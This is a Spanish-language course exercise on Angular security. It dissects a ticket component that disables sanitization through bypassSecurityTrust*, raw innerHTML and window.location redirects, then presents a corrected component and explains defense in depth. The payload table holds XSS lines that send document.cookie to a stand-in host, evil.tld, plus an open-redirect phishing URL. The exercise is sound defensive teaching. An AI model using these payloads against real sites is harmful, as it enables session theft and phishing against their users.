# Módulo 5 · Objetivo 6 — Ejercicio de Defensa Angular: Sanitización y `bypassSecurityTrust*`

## Consigna
Angular escapa por defecto la interpolación `{{ }}` y sanitiza lo que va a `[innerHTML]`, `[href]` o `[src]`. Un componente de un panel de soporte de Bitsion **desactivó esas protecciones** "porque el HTML se veía mal". Identificar los puntos vulnerables, mostrar payloads e impacto, reescribir el componente corregido y responder las preguntas conceptuales. El atacante controla el campo **`message`** y el parámetro de ruta **`returnUrl`** (y también `title` y `authorWebsite`, que vienen del ticket).

---

## 1. Puntos vulnerables y qué hace cada API

### (A) `bypassSecurityTrustHtml(t.message)` → `[innerHTML]`
```ts
this.messageHtml = this.sanitizer.bypassSecurityTrustHtml(t.message);
```
**Qué hace la API:** `bypassSecurityTrustHtml(value)` marca un string como **`SafeHtml` de confianza**, de modo que cuando se enlaza a `[innerHTML]` Angular **NO lo sanitiza** y lo inserta **tal cual**. Es decir, apaga a propósito la defensa anti-XSS de Angular para ese valor. Como `t.message` lo controla el atacante → **XSS almacenado**.

### (B) `bypassSecurityTrustUrl(t.authorWebsite)` → `[href]`
```ts
this.profileUrl = this.sanitizer.bypassSecurityTrustUrl(t.authorWebsite);
```
**Qué hace la API:** `bypassSecurityTrustUrl(value)` marca un string como **`SafeUrl` de confianza** para usarse en `[href]`/`[src]`, haciendo que Angular **no filtre esquemas peligrosos** como `javascript:`. Normalmente Angular neutraliza `javascript:` en una URL; con el bypass, lo deja pasar → **XSS por esquema `javascript:`**.

### (C) `this.el.nativeElement.querySelector('#title').innerHTML = t.title`
```ts
this.el.nativeElement.querySelector('#title').innerHTML = t.title;
```
**Qué hace:** `ElementRef.nativeElement` da **acceso directo al nodo del DOM**, salteando por completo a Angular. Escribir en `.innerHTML` inserta **HTML crudo** sin que el sanitizador de Angular lo vea nunca. Con `t.title` controlado → **DOM-XSS**. Además rompe SSR y es una mala práctica que la propia doc de Angular desaconseja.

### (D) `window.location.href = this.returnUrl`
```ts
goBack() { window.location.href = this.returnUrl; }
```
**Qué hace:** asigna a `window.location.href` un valor **controlado por el usuario** (`returnUrl` del query string). Esto habilita dos cosas: un **Open Redirect** (navegar a un sitio externo de phishing) y, si el valor es `javascript:...`, **ejecución de JS** (DOM-XSS), porque asignar `location.href = 'javascript:...'` ejecuta el script.

### (Extra) `document.write` (mencionada en la consigna)
Aunque este componente no la usa, `document.write(markup)` escribe **markup crudo** directamente en el documento mientras se parsea. Con datos del usuario es un **sink clásico de DOM-XSS** (equivalente a `innerHTML` pero a nivel documento) y además puede **borrar toda la página** si se llama después de cargar. Nunca debe recibir datos no confiables.

> **Resumen:** las cuatro fallas son `bypassSecurityTrustHtml` (A), `bypassSecurityTrustUrl` (B), acceso directo al DOM con `nativeElement.innerHTML` (C) y redirección con dato de la URL (D). Todas **desactivan o esquivan** la sanitización que Angular aplicaría por defecto.

---

## 2. Payload e impacto de cada punto

| # | Payload (campo controlado) | Qué pasa | Impacto |
|---|---|---|---|
| **A** | `message` = `<img src=x onerror="fetch('https://evil.tld/?c='+document.cookie)">` | `[innerHTML]` sin sanitizar ejecuta el `onerror`. | **XSS almacenado**: se ejecuta en el navegador de todo el que abra el ticket (incluido el admin de soporte). Robo de token de `localStorage`, acciones como la víctima, keylogging. |
| **B** | `authorWebsite` = `javascript:fetch('https://evil.tld/?c='+document.cookie)` | El `[href]` conserva el esquema `javascript:`; al hacer clic en "Sitio del autor" se ejecuta. | **XSS** al interactuar con el link: robo de sesión/acciones en nombre de la víctima. |
| **C** | `title` = `<img src=x onerror="alert(document.domain)">` | `nativeElement.innerHTML = title` inyecta HTML crudo sin pasar por Angular. | **DOM-XSS** al cargar el componente, sin interacción del usuario. |
| **D** | `returnUrl` = `javascript:fetch('https://evil.tld/?c='+document.cookie)` <br> o `returnUrl` = `https://evil.tld/login-bitsion` | Al tocar "Volver": el primero **ejecuta JS**; el segundo **redirige a un sitio externo**. | **DOM-XSS** y/o **Open Redirect → phishing** (lleva a la víctima a un clon del login con el dominio de confianza como trampolín). |

---

## 3. Componente corregido

### `ticket-detail.component.ts`
```ts
import { Component, OnInit } from '@angular/core';
import { ActivatedRoute, Router } from '@angular/router';
import { TicketService } from './ticket.service';

// Lista BLANCA de rutas internas permitidas para "Volver"
const ALLOWED_RETURN_URLS = ['/', '/tickets', '/dashboard'];

@Component({
  selector: 'app-ticket-detail',
  templateUrl: './ticket-detail.component.html'
})
export class TicketDetailComponent implements OnInit {
  title = '';
  message = '';            // texto plano
  messageHtml = '';        // HTML enriquecido YA sanitizado (en el server); se liga sin bypass
  authorWebsite: string | null = null;
  returnUrl = '/';

  constructor(
    private route: ActivatedRoute,
    private router: Router,
    private tickets: TicketService
  ) {}

  ngOnInit() {
    // (D) returnUrl validado contra lista blanca de rutas internas
    const raw = this.route.snapshot.queryParamMap.get('returnUrl') ?? '/';
    this.returnUrl = ALLOWED_RETURN_URLS.includes(raw) ? raw : '/';

    this.tickets.get(this.route.snapshot.params['id']).subscribe(t => {
      this.title = t.title;              // (C) texto plano -> interpolación
      this.message = t.message;          // (A) texto plano -> interpolación
      this.messageHtml = t.messageHtml;  // HTML ya sanitizado en el server (lista blanca)
      this.authorWebsite = this.safeHttpUrl(t.authorWebsite); // (B) URL validada
    });
  }

  // Solo http/https; cualquier otro esquema (javascript:, data:, etc.) -> null
  private safeHttpUrl(url: string | null | undefined): string | null {
    if (!url) return null;
    try {
      const u = new URL(url, window.location.origin);
      return (u.protocol === 'http:' || u.protocol === 'https:') ? u.href : null;
    } catch {
      return null;
    }
  }

  goBack() {
    // Navegación interna por el Router (no window.location con dato del usuario)
    this.router.navigateByUrl(this.returnUrl);
  }
}
```

### `ticket-detail.component.html`
```html
<!-- (C) Texto plano: interpolación, Angular escapa -->
<h2>{{ title }}</h2>

<!-- (A) Opción simple: el mensaje como texto plano -->
<p>{{ message }}</p>

<!-- (A) Opción con HTML enriquecido: [innerHTML] SIN bypass.
     Angular lo sanitiza automáticamente (quita <script>, on*, javascript:, etc.).
     Idealmente messageHtml YA viene sanitizado del servidor con lista blanca. -->
<div [innerHTML]="messageHtml"></div>

<!-- (B) href solo si la URL pasó la validación http/https -->
<a *ngIf="authorWebsite" [href]="authorWebsite" rel="nofollow noopener noreferrer">
  Sitio del autor
</a>

<button (click)="goBack()">Volver</button>
```

**Qué cambió**
| Falla | Fix |
|---|---|
| A — `bypassSecurityTrustHtml` | Se elimina el bypass. Texto → `{{ message }}`; si hace falta rich HTML → `[innerHTML]` **sin** bypass (Angular sanitiza) y/o sanitizado en el servidor con lista blanca. |
| B — `bypassSecurityTrustUrl` | Se elimina el bypass y se **valida el esquema** (`http`/`https`) con `URL`; si no pasa, no se arma el link. |
| C — `nativeElement.innerHTML` | Se elimina el acceso directo al DOM: el título va por **interpolación** `{{ title }}` en el `<h2>`. |
| D — `window.location.href` | Se valida `returnUrl` contra **lista blanca** de rutas internas y se navega con `router.navigateByUrl` (no redirección cruda con dato del usuario). |

---

## 4. ¿Cuándo SÍ es legítimo usar `bypassSecurityTrust*`?

Solo para **contenido propio, estático y totalmente bajo control del desarrollador**, **nunca** para datos del usuario (ni de terceros, ni derivados de usuario). Condiciones que deben cumplirse **todas**:

- El valor es una **constante en el código** o proviene de una **fuente 100% confiable que vos controlás** (no de la API con datos de usuario, ni de query params, ni de `postMessage`, etc.).
- **No contiene ninguna entrada del usuario**, ni siquiera concatenada o interpolada parcialmente.
- Fue **revisado** y su contenido es conocido en tiempo de desarrollo (p. ej. un **SVG/ícono fijo**, un fragmento de HTML de marca, un `<iframe>` hacia un origen propio hardcodeado).
- Se usa como **última opción**, acotado al valor mínimo necesario.

Ejemplo legítimo: `this.sanitizer.bypassSecurityTrustHtml('<svg viewBox="0 0 24 24">…ícono fijo…</svg>')` definido como literal en el componente. En cuanto una parte del valor venga del usuario, el bypass deja de ser válido.

---

## 5. ¿Por qué el frontend Angular sigue necesitando validación/codificación en el servidor?

Porque **el servidor es el límite de confianza autoritativo** y Angular solo es una **segunda línea** de defensa en el navegador:

- **La API se puede llamar directo**, sin pasar por Angular (curl, Postman, scripts, otra app). El atacante no usa tu UI; cualquier defensa de cliente **no se ejecuta** en ese camino. Si el servidor no valida/sanitiza, el payload entra igual.
- **El dato persistido se sirve a muchos consumidores:** otros usuarios, el admin, una **app móvil**, reportes, mails, exportaciones — ninguno tiene el sanitizador de Angular. Un **XSS almacenado** debe cortarse en el servidor, que es el punto común a todos.
- **Angular solo protege su propio render**, y únicamente si **no se lo desactiva** (justo lo que mostró este ejercicio). Tampoco impone **autorización** ni **integridad de datos**: eso es responsabilidad del servidor.

**Rol de Angular como segunda línea:** en el navegador, el **auto-escape de la interpolación `{{ }}`** y la **sanitización automática** de `[innerHTML]`/`[href]`/`[src]` reducen el **DOM-XSS** y los errores de render, siempre que no se use `bypassSecurityTrust*` ni acceso crudo al DOM. Es **defensa en profundidad**: el servidor valida/codifica/sanitiza como barrera autoritativa, y Angular agrega una capa más en el cliente. Las dos capas, cada una en su límite.

---

## Referencias
- Angular — Security best practices: https://angular.dev/best-practices/security
- OWASP — DOM-based XSS Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html
